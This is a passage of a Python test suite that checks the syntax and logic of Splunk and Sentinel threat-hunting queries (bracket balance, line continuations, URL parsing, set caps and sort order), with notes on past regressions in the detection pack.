                out.append(m.group(1).replace("''", "'"))
            elif m.group(2) is not None:
                out.append(m.group(2).replace('""', '"'))
            else:
                out.append(re.sub(r"\\(.)", r"\1", m.group(3) if m.group(3) is not None else m.group(4)))
        return out

    def regexes(self, text, splunk):
        return {self.normal(s, splunk) for s in self.strings(text, splunk)
                if self.REGEX_META.search(s) and len(s) >= 8}

    def test_an_expression_both_platforms_carry_is_the_same_expression(self):
        kql = dict(kql_units())
        failures, compared = [], 0
        for fname, name, keys in splunk_searches():
            m = re.match(DETECTION_ID, name)
            if not m or m.group(0) not in kql:
                continue
            uid = m.group(0)
            a, b = self.regexes(keys["search"], True), self.regexes(kql[uid], False)
            forms = self.SPLUNK_FORM.get(uid, {})
            for expr in forms:
                self.assertIn(expr, a, f"{uid}: the Splunk form listed here is gone; take it off the list")
            a = {forms[x][0] if x in forms else x for x in a} - {None}
            differs = bool((a - b) and (b - a))
            if uid in self.REGEX_DIFFERS:
                self.assertTrue(differs, f"{uid} no longer differs; take it off REGEX_DIFFERS")
                continue
            compared += 1
            if differs:
                failures.append("%s\n    splunk only:   %s\n    sentinel only: %s" % (
                    uid, " ;; ".join(sorted(a - b))[:300], " ;; ".join(sorted(b - a))[:300]))
        self.assertEqual(failures, [], "\n" + "\n".join(failures))
        self.assertGreater(compared, 20)


class SortAfterConvertTests(unittest.TestCase):
    """In the draft of splunk-hunting.conf, H-AGT-032, H-AGT-039 and H-AGT-043 ran
    `convert ctime(first_seen)` and then sorted on the same field, which orders the rows by the
    text of the date and not by the time. Fixed by hand in review; nothing pinned it."""

    def test_no_search_sorts_on_a_field_it_has_already_turned_into_text(self):
        seen = 0
        for fname, name, keys in splunk_searches():
            converted = set()
            for cmd in spl_commands(keys["search"]):
                seen += 1
                if cmd.startswith("convert"):
                    converted |= set(re.findall(r"\bctime\((\w+)\)", cmd))
                elif cmd.startswith(("eval", "fieldformat")):
                    converted |= set(re.findall(r"(\w+)\s*=\s*strftime\(\s*\1\b", cmd))
                elif cmd.startswith("sort"):
                    fields = set(re.findall(r"[A-Za-z_]\w*", unquote(cmd[4:])))
                    self.assertFalse(fields & converted,
                                     f"{fname} [{name[:40]}]: sorts on {sorted(fields & converted)} after convert ctime()")
        self.assertGreater(seen, 200)



class KqlShapeTests(unittest.TestCase):
    """dcount(TenantId) shipped in H-AGT-016 from 2026-11-05 to 2026-11-24: Microsoft's table
    references describe TenantId as the Log Analytics workspace ID, so the count is always 1.
    toint() of a comparison shipped in the draft of H-AGT-038 seven times and was rewritten as
    iff(..., 1, 0) in review."""

    def test_the_workspace_id_is_not_counted_as_a_tenant(self):
        for uid, body in kql_units():
            self.assertNotRegex(body, r"dcount\(\s*TenantId\s*\)", uid)
            self.assertNotRegex(body, r"\bby\b[^|\n]*\bTenantId\b", uid)

    def test_a_set_whose_length_is_counted_is_not_capped(self):
        # H-AGT-089 shipped make_set(Signal, 4) over five signals and H-AGT-039 make_set(Signal, 10)
        # over thirteen, and each then counted or sorted by array_length(Signals): the count
        # stopped at the cap. Found by review on 2026-12-12; six more hunts had a cap that
        # happened to fit, until the next signal is added.
        counted = set()
        for uid, body in kql_units():
            if "array_length(Signals)" in body and "make_set(Signal" in body:
                self.assertNotRegex(body, r"Signals = make_set\(Signal\s*,", uid)
                self.assertIn("Signals = make_set(Signal)", body, uid)
                counted.add(uid)
        self.assertEqual(counted, {"H-AGT-014", "H-AGT-039", "H-AGT-054", "H-AGT-068", "H-AGT-070", "H-AGT-084", "H-AGT-086",
                                   "H-AGT-089", "H-AGT-091", "H-AGT-092", "H-AGT-093", "H-AGT-096", "H-AGT-097", "H-AGT-098",
                                   "H-AGT-099"})

    def test_a_comparison_is_not_cast_to_a_number(self):
        for uid, body in kql_units():
            self.assertNotRegex(body, r"\bto(?:int|long)\(\s*[^()]*\b(?:contains|has|startswith|endswith)\b", uid)

    def test_a_url_is_parsed_only_where_it_carries_a_scheme(self):
        # Third retrospective, P3B-01: H-AGT-058 took its paths with parse_url(Url).Path. Microsoft
        # Learn says parse_url() takes "An absolute URL, including its scheme", and the ASIM web
        # session schema says a WebServerSession Url "would typically not include the schema and
        # server", so on the web-server records the hunt is for every row had the same empty Path
        # and the 100-distinct-path test could not pass. H-AGT-010, H-AGT-029 and two Sentinel rules
        # had the same shape; the egress domain reads were already guarded. Every parse_url() must
        # be the true arm of an iff() that tests its own argument for "://".
        seen = 0
        for uid, body in kql_units():
            for m in re.finditer(r"\bparse_url\(\s*([^()]*?)\s*\)", body):
                seen += 1
                guard = r'iff\(\s*' + re.escape(m.group(1)) + r'\s+has\s+"://"\s*,\s*tostring\(\s*$'
                self.assertRegex(body[:m.start()], guard,
                                 f'{uid}: parse_url({m.group(1)}) is not guarded by iff({m.group(1)} has "://", ...)')
        self.assertGreater(seen, 5)


class HuntTextTests(unittest.TestCase):
    """What the comment above a Sentinel hunt says of the query, where the query can be asked."""

    def setUp(self):
        text = read_asset("hunting.kql")
        self.hunts = {re.search(r"H-AGT-\d{3}", b).group(0): b for b in re.split(r"(?m)^(?=// --- H-AGT-)", text)[1:]}

    def test_a_baseline_that_stops_short_of_the_last_day_is_given_its_own_length(self):
        # REGRESSION: a baseline read from ago(30d) to ago(1d) is 29 days long. Two comments gave it
        # the outer number, and the Splunk twin of one said 29.
        seen = 0
        for hunt, block in self.hunts.items():
            comment = " ".join(l.lstrip("/ ") for l in block.splitlines() if l.startswith("//"))
            for outer, inner in re.findall(r"between \(ago\((\d+)d\) \.\. ago\((\d+)d\)\)", block):
                seen += 1
                self.assertNotRegex(comment, rf"\b(?:prior|previous|preceding) {outer} days\b",
                                    f"{hunt}: the baseline is {int(outer) - int(inner)} days")
        self.assertGreater(seen, 2)

    def test_the_lists_read_over_the_network_are_two_and_say_so(self):
        # A list fetched at every run is whatever its publisher's file holds that day, and an emptied
        # file reads as a clean result. A new one is named here, in the README and in its comment.
        fetched = {h: re.findall(r"externaldata\([^)]*\)\s*\[@\"([^\"]+)\"\]", b) for h, b in self.hunts.items() if "externaldata" in b}
        self.assertEqual(fetched, {
            "H-AGT-045": ["https://raw.githubusercontent.com/wiz-sec-public/wiz-research-iocs/main/reports/agentic_attacks_in_the_wild_iocs.csv"],
            "H-AGT-063": ["https://raw.githubusercontent.com/Cisco-Talos/IOCs/main/2026/11/artex-and-beyond.txt"]})
        for hunt in fetched:
            comment = " ".join(l.lstrip("/ ") for l in self.hunts[hunt].splitlines() if l.startswith("//"))
            self.assertIn("before you read an empty result as clean", comment, hunt)
        self.assertNotIn("externaldata", read_asset("sentinel-rules.yaml"))


class BracketTests(unittest.TestCase):
    """R-D-AGT-026's search closed one bracket more than it opened, from 2026-11-25 to 2027-01-02. A
    search like that does not parse, so the rule could not run, and every other test here passed:
    they read names, lists and numbers, and none reads whether a bracket has its pair. Every search
    of the .conf files and every Sentinel query is read here. No Splunk and no Sentinel was at hand
    to run them."""

    PAIRS = {")": "(", "]": "[", "}": "{"}

    @classmethod
    def _fault(cls, text, kql):
        """What is wrong with the brackets outside quotation marks, or None. In KQL a backslash is a
        plain character inside @"..." and two slashes outside a string open a comment."""
        opened, quote, verbatim, i = [], None, False, 0
        while i < len(text):
            c = text[i]
            if quote:
                if c == "\\" and not verbatim:
                    i += 1
                elif c == quote:
                    quote = None
            elif c in "\"'":
                quote, verbatim, start = c, kql and text[i - 1:i] == "@", i
            elif kql and text.startswith("//", i):
                i = text.find("\n", i)
                if i < 0:
                    break
            elif c in "([{":
                opened.append((c, i))
            elif c in cls.PAIRS and (not opened or opened.pop()[0] != cls.PAIRS[c]):
                return f"{c} closes nothing: ...{text[max(0, i - 60):i + 1]!r}"
            i += 1
        if quote:
            return f"a quotation mark is not closed: {text[start:start + 60]!r}"
        return f"{opened[-1][0]} is not closed: {text[opened[-1][1]:][:60]!r}" if opened else None

    def test_every_bracket_of_every_query_has_its_pair(self):
        # REGRESSION: R-D-AGT-026 had one closing bracket too many before its BY clause.
        faults, searches, queries = [], 0, 0
        for fname, name, keys in splunk_searches():
            searches += 1
            fault = self._fault(re.sub(r"\\\n", "\n", keys["search"]), kql=False)
            faults += [f"{fname} [{name[:40]}]: {fault}"] if fault else []
        for uid, body in kql_units():
            queries += 1
            fault = self._fault(body, kql=True)
            faults += [f"{uid} on Sentinel: {fault}"] if fault else []
        self.assertEqual(faults, [], "\n" + "\n".join(faults))
        self.assertGreater(searches, 100)
        self.assertGreater(queries, 100)

    def test_the_count_reads_strings_and_comments_as_each_language_does(self):
        for text, kql, good in (
                ('where (a="x)" OR b="\\"(")', False, True),
                ('where (a="x"))', False, False),
                ('where (a="x"', False, False),
                ('[search (a=1])', False, False),
                (r'T | where a matches regex @"\(" // ) a comment', True, True),
                (r'T | where a == "\"(" and (b == @"c:\")', True, True),
                ('T | where a in ("x", "y")) // ( a comment', True, False)):
            self.assertEqual(self._fault(text, kql) is None, good, text)


class ContinuationTests(unittest.TestCase):
    """The continuation check used to cover the hunts file only, 13 of the pack's searches. A line
    that loses its backslash cuts the search short there, and the rest is read as stanza keys or
    dropped, silently."""

    KNOWN_KEYS = re.compile(r"^(description|search|enableSched|cron_schedule|dispatch\.(earliest|latest)_time|"
                            r"alert\.suppress(\.fields|\.period)?|alert\.track|counttype|relation|quantity|"
                            r"action\.[\w.]+|schedule_window|disabled|is_visible|request\.ui_dispatch_app)$")

    def test_every_search_in_every_conf_file_is_continued_to_its_end(self):
        seen = 0
        for fname, name, keys in splunk_searches():
            lines = keys["search"].split("\n")
            seen += 1
            for line in lines[:-1]:
                self.assertTrue(line.endswith(" \\"), f"{fname} [{name[:40]}]: {line[-50:]!r}")
            self.assertFalse(lines[-1].endswith("\\"), f"{fname} [{name[:40]}]: last line ends in a backslash")
            for line in lines[1:]:
                self.assertRegex(line, r"^\s*[|\[\]]",
                                 f"{fname} [{name[:40]}]: continuation that is neither a pipe nor a subsearch bracket: {line[:50]!r}")
        self.assertGreater(seen, 50)

    def test_a_lost_backslash_does_not_turn_the_rest_of_a_search_into_keys(self):
        # After a line with no trailing backslash the value is over. If what follows is the tail of
        # a search, Splunk reads it as a key ("| eval x" up to its first "="), or drops it. Either
        # way it is not one of the keys these files use.
        for fname in CONF_FILES:
            for name, keys in conf_stanzas(read_asset(fname)):
                for key in keys:
                    self.assertRegex(key, self.KNOWN_KEYS, f"{fname} [{name[:40]}]: unexpected key {key!r}")
            cont = False
            for line in read_asset(fname).splitlines():
                if not cont and line.strip() and not line.startswith(("#", "[")):
                    self.assertRegex(line, r"^[A-Za-z_.0-9]+\s*=", f"{fname}: stray line {line[:60]!r}")
                cont = line.endswith("\\") and not line.startswith("#")


if __name__ == "__main__":
    unittest.main()
